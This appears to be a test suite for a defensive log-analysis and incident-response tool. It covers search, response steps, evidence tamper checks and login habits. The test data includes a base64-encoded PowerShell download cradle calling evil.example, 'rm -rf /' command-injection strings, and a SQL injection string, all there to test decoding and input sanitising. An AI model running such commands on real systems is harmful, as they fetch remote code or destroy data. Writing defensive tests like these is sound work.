"""Tests for search, response steps, evidence checks, notes, habits, and the remembered window."""

from __future__ import annotations

import base64
import json
import socket
import sqlite3
import time
from datetime import datetime, timedelta, timezone

import pytest

from sentinel.core.config import ConfigService
from sentinel.core.database import get_connection, init_database
from sentinel.core.errors import explain_error
from sentinel.core.query import EVENT_FIELDS, around, matches, parse
from sentinel.modules import evidence
from sentinel.modules.correlation.navigator import navigator_layer
from sentinel.modules.correlation.report_data import load_findings, report_data
from sentinel.modules.correlation.reports import ReportExporter
from sentinel.modules.detection import ALL_RULES, DetectionService
from sentinel.modules.detection.decode import decoded_parts
from sentinel.modules.detection.logins import login_summary
from sentinel.modules.detection.response import _BY_RULE, _STEPS, advice_for, advice_text
from sentinel.modules.detection.unusual import LoginHabits, ProgramHabits
from sentinel.modules.find import find_everywhere
from sentinel.modules.logs.importer import LogImporter
from sentinel.modules.logs.preset import build_default_registry

ATTACK = "".join(
    f"Jan 15 10:00:{s:02d} web1 sshd[{s}]: Failed password for root from 203.0.113.66 port {4000 + s} ssh2\n" for s in range(20)
) + "Jan 15 10:01:00 web1 sshd[99]: Accepted password for root from 203.0.113.66 port 5000 ssh2\nJan 15 11:00:00 web1 cron[1]: job done\n"


@pytest.fixture
def case(tmp_path):
    db = init_database(tmp_path / "case.db")
    log = tmp_path / "auth.log"
    log.write_text(ATTACK, encoding="utf-8")
    LogImporter(build_default_registry(), db).import_file(log)
    service = DetectionService(db)
    service.scan_logs()
    return service, log


# --- Search ----------------------------------------------------------- #
def test_search_words():
    def found(text, body="failed password for root", time="2026-01-15T10:00:00+00:00", **fields):
        return matches(parse(text, EVENT_FIELDS), body, fields, time)

    assert found("password failed") and found('"failed password"') and not found('"password failed"')
    assert found("-sshd") and not found("-root")
    assert found("ip:203.0", ip="203.0.113.66") and not found("ip:10.", ip="203.0.113.66") and found("-ip:10.", ip="203.0.113.66")
    assert found("after:2026-01-15") and not found("before:2026-01-15") and found('before:"2026-01-15 10:01"')
    assert not found("after:2026-01-15", time=None)
    assert found("after:20x")  # still being typed
    assert parse("http://evil.example", EVENT_FIELDS)[0].text == "http://evil.example"
    assert around("2026-01-15T10:00:00+00:00", 5) == ["after:2026-01-15T09:55:00", "before:2026-01-15T10:05:00"]
    assert around(None, 5) == []


def test_find_everywhere(case):
    service, log = case
    results = find_everywhere(service.db_path, "203.0.113.66")
    assert {"Finding", "Event"} <= {r["kind"] for r in results}
    assert [r["target"] for r in find_everywhere(service.db_path, "auth.log") if r["kind"] == "Log file"] == [str(log)]
    assert find_everywhere(service.db_path, "' OR 1=1 --") == [] and find_everywhere(service.db_path, " ") == []


def test_login_summary(case):
    rows = login_summary(case[0].db_path)
    assert [(r["ip"], r["user"], r["failed"], r["succeeded"]) for r in rows] == [("203.0.113.66", "root", 20, 1)]


# --- What to do next ---------------------------------------------------- #
def test_every_rule_has_steps():
    assert set(_BY_RULE) | {r for r in ALL_RULES if r.startswith("SEN-I")} == set(ALL_RULES)
    assert {name for names in _BY_RULE.values() for name in names.split()} <= set(_STEPS)
    for rule in ALL_RULES:
        assert advice_for({"detection_rule": rule, "observed_data": {}}) or rule in ("SEN-N006",), rule


def test_commands_contain_only_safe_values():
    finding = {"detection_rule": "SEN-L003", "observed_data": {"source_ip": "203.0.113.66", "username": "WEB1\\bob"}}
    text = advice_text(finding)
    assert "-RemoteAddress 203.0.113.66 " in text and "Disable-LocalUser -Name 'bob'" in text and "iptables -I INPUT -s 203.0.113.66 " in text
    finding["observed_data"] = {"source_ip": "1.1.1.1; rm -rf /", "username": "x'; rm -rf / #"}
    assert not any("rm -rf" in step[k] for step in advice_for(finding) for k in ("windows", "linux"))
    finding["observed_data"] = {"source_ip": "10.0.0.5"}
    assert "inside your network" in advice_text(finding)
    finding["observed_data"] = {"source_ip": "2001:db8::5"}
    assert "ip6tables -I INPUT -s 2001:db8::5" in advice_text(finding)


def test_base64_is_decoded():
    inner = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://evil.example/a')".encode("utf-16-le")).decode()
    outer = base64.b64encode(f"powershell -enc {inner}".encode()).decode()
    parts = decoded_parts(f"cmd /c {outer}")
    assert parts[0].startswith("powershell -enc") and "evil.example" in parts[1]
    assert decoded_parts("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe d41d8cd98f00b204e9800998ecf8427e") == []


# --- Evidence ----------------------------------------------------------- #
def test_changed_evidence_is_noticed(case):
    service, log = case
    assert [f["state"] for f in evidence.verify(service.db_path)] == [evidence.UNCHANGED]
    log.write_text(ATTACK + "x", encoding="utf-8")
    assert [f["state"] for f in evidence.verify(service.db_path)] == [evidence.CHANGED]
    log.unlink()
    assert [f["state"] for f in evidence.verify(service.db_path)] == [evidence.MISSING]


def test_activity_record_shows_tampering(case):
    service, _log = case
    finding = service.list_findings()[0]["finding_id"]
    service.set_status(finding, "confirmed")
    service.set_note(finding, "Called the owner")
    with get_connection(service.db_path) as conn:
        assert [a["action"] for a in evidence.activity(conn)] == ["Note changed", "Finding reviewed", "File opened"]
        assert evidence.broken_entry(conn) is None
        conn.execute("DELETE FROM activity WHERE id = 3")
        assert evidence.broken_entry(conn) == 3
        conn.execute("UPDATE activity SET detail = 'nothing' WHERE id = 1")
        assert evidence.broken_entry(conn) == 1


def test_note_survives_a_new_scan_and_is_in_the_report(case, tmp_path):
    service, _log = case
    finding = service.list_findings()[0]["finding_id"]
    service.set_note(finding, "Called the <owner>")
    service.scan_logs()
    assert next(f for f in service.list_findings() if f["finding_id"] == finding)["note"] == "Called the <owner>"
    with get_connection(service.db_path) as conn:
        found = load_findings(conn)
        data = report_data(found, evidence.evidence_files(conn), evidence.activity(conn))
    page = (ReportExporter(output_dir=tmp_path).export_html(data, "r")).read_text(encoding="utf-8")
    assert "Called the &lt;owner&gt;" in page and "What to do next" in page and "What was done" in page and "Other data" not in page
    layer = navigator_layer(found)
    assert any(t["techniqueID"].startswith("T1110") for t in layer["techniques"]) and json.dumps(layer)


# --- Habits ------------------------------------------------------------- #
def test_unusual_logins():
    habits = LoginHabits()
    start = datetime(2026, 1, 1, 9, tzinfo=timezone.utc)

    def login(day, hour=0, ip="10.0.0.5", user="alice"):
        return list(habits.add(user, ip, (start + timedelta(days=day, hours=hour)).timestamp()))

    assert not any(login(day, hour) for day in range(7) for hour in range(4))
    assert not login(8, 1, "10.0.200.7")  # the same network
    assert "First login" in login(9, 1, "203.0.113.66")[0][0]
    assert not login(10, 1, "203.0.113.70")  # known by now
    assert "unusual hour" in login(11, 16)[0][0]
    assert not login(12, 16, user="bob") and not login(12, 16, "127.0.0.1") and not login(12, 16, user="PC1$")


def test_first_time_programs():
    habits, day = ProgramHabits(), 86400
    for n in range(210):
        assert habits.add("pc", rf"C:\\Windows\\System32\\tool{n % 7}.exe", 1_770_000_000 + n % 6 * day) is None
    later = 1_770_000_000 + 7 * day
    assert habits.add("pc", r"C:\\Program Files\\New\\new.exe", later) is None
    assert "earlier program starts" in habits.add("pc", r"C:\\Users\\a\\Downloads\\invoice.exe", later)
    assert habits.add("pc", r"C:\\Users\\a\\Downloads\\invoice.exe", later) is None
    assert habits.add("other", r"C:\\Users\\a\\Downloads\\invoice.exe", later) is None


# --- Errors --------------------------------------------------------------- #
def test_errors_say_what_to_do(tmp_path):
    with pytest.raises(OSError) as missing:
        (tmp_path / "gone.log").read_text()
    assert "moved, renamed, or deleted" in explain_error(missing.value)
    assert "internet connection" in explain_error(socket.gaierror(11001, "getaddrinfo failed"))
    assert "busy" in explain_error(sqlite3.OperationalError("database is locked"))
    assert explain_error(ValueError("Choose another file.")) == "Choose another file."
    assert "KeyError" in explain_error(KeyError())


# --- Window ----------------------------------------------------------------- #
def _wait(qapp, condition):
    end = time.monotonic() + 15
    while not condition() and time.monotonic() < end:
        qapp.processEvents()
        time.sleep(0.01)
    assert condition()


def test_window_search_guide_and_memory(qapp, case, tmp_path):
    from sentinel.gui.main_window import MainWindow

    service, log = case
    config = ConfigService(tmp_path / "settings.json")
    config.settings.database_path = str(service.db_path)
    window = MainWindow(config)
    window.resize(1200, 800)
    window.show()
    assert window.dashboard.guide_box.isVisibleTo(window.dashboard)

    window.find_box.setText("203.0.113.66")
    _wait(qapp, lambda: window.search_page.table.rowCount() > 2)
    assert window.stack.currentWidget() is window.search_page
    window.search_page.open_row(0)
    assert window.stack.currentWidget() is window.detections_panel and window.detections_panel.current_finding()
    assert "What to do next" in window.detections_panel.detail.toPlainText() and window.find_box.text() == ""

    window.detections_panel._show_events()
    assert window.stack.currentWidget() is window.log_viewer and 0 < window.log_viewer.model.rowCount() < 22
    window.log_viewer.tabs.setCurrentWidget(window.log_viewer.logins_table)
    _wait(qapp, lambda: window.log_viewer.logins_table.rowCount() == 1)

    window.log_viewer.search.setText("user:root")
    window.log_viewer.saved_searches.save("Root")
    window.detections_panel.severity_combo.setCurrentIndex(2)
    keeper = window._state._tables["detections.table"]
    keeper.restore([100, 300, 80, 120, 130, 90, 77])

    window.show_page("investigations")
    window.investigations_panel.verify_evidence()
    _wait(qapp, lambda: window.investigations_panel._verify_job is None)
    assert window.investigations_panel.evidence_table.item(0, 1).text() == evidence.UNCHANGED
    window.investigations_panel.export_report(tmp_path / "report.html", "html")
    assert window._ui["guide_done"] == ["story", "report"]
    window.close()

    config = ConfigService(tmp_path / "settings.json")
    config.load()
    again = MainWindow(config)
    assert again.sidebar.current_key() == "investigations"
    assert again.log_viewer.search.text() == "user:root" and again.log_viewer.saved_searches._saved == {"Root": "user:root"}
    assert again.detections_panel.severity_combo.currentData() == "high"
    assert again._state._tables["detections.table"].widths()[6] == 77
    again.close()


def test_saved_capture_can_be_shown_again(qapp, tmp_path):
    from sentinel.gui.network_panel import NetworkPanel
    from sentinel.modules.detection.demo import write_demo_evidence

    db = init_database(tmp_path / "n.db")
    _logs, capture = write_demo_evidence(tmp_path / "demo")
    panel = NetworkPanel(db)
    panel.parse_capture(capture)
    _wait(qapp, lambda: not panel.current_task)
    rows = panel.conv_table.rowCount()
    other = NetworkPanel(db)
    other.show_saved(other._saved_ids[0])
    assert other.conv_table.rowCount() == rows > 0
    address = other.conv_table.item(0, 0).text()
    result = next(r for r in find_everywhere(db, address) if r["kind"] == "Conversation")
    other.show_saved(result["capture"], address)
    shown = [r for r in range(rows) if not other.conv_table.isRowHidden(r)]
    assert 0 < len(shown) and all(address in (other.conv_table.item(r, 0).text(), other.conv_table.item(r, 1).text()) for r in shown)


def test_columns_can_be_dragged_and_fit_the_content_until_then(qapp):
    from PySide6.QtCore import QEvent, QPoint, QPointF, Qt
    from PySide6.QtGui import QEnterEvent
    from PySide6.QtTest import QTest
    from PySide6.QtWidgets import QApplication, QHeaderView

    from sentinel.gui.ui_state import ColumnKeeper
    from sentinel.gui.widgets import make_table

    table = make_table(["A", "B", "C"], stretch=2)
    table.resize(600, 300)
    table.show()
    keeper, header = ColumnKeeper(table), table.horizontalHeader()
    area = header.viewport()
    QApplication.sendEvent(area, QEnterEvent(QPointF(5, 5), QPointF(5, 5), QPointF(5, 5)))
    QApplication.sendEvent(area, QEvent(QEvent.Leave))
    assert header.sectionResizeMode(0) == QHeaderView.ResizeToContents and not keeper.changed
    QApplication.sendEvent(area, QEnterEvent(QPointF(5, 5), QPointF(5, 5), QPointF(5, 5)))
    before, edge = header.sectionSize(0), header.sectionSize(0) - 1
    QTest.mousePress(area, Qt.LeftButton, Qt.NoModifier, QPoint(edge, 8))
    QTest.mouseMove(area, QPoint(edge + 60, 8))
    QTest.mouseRelease(area, Qt.LeftButton, Qt.NoModifier, QPoint(edge + 60, 8))
    assert keeper.changed and header.sectionSize(0) > before + 30
    QApplication.sendEvent(area, QEvent(QEvent.Leave))
    assert header.sectionSize(0) > before + 30


def test_event_menu_and_timeline_filter(qapp, case):
    from sentinel.gui.investigations_panel import InvestigationsPanel
    from sentinel.gui.logs.log_viewer import event_searches

    record = {"source_ip": "203.0.113.66", "username": "Bob Smith", "timestamp": "2026-01-15T10:00:00+00:00"}
    texts = [text for _label, text in event_searches(record, "ssh")]
    assert texts[:3] == ["ip:203.0.113.66", "ssh -ip:203.0.113.66", 'user:"Bob Smith"'] and texts[-1].startswith("after:2026-01-15T09:55:00")
    panel = InvestigationsPanel(case[0].db_path)
    everything = panel.timeline_table.rowCount()
    panel.tl_search.setText("cron")
    assert panel.timeline_table.rowCount() == 1 < everything
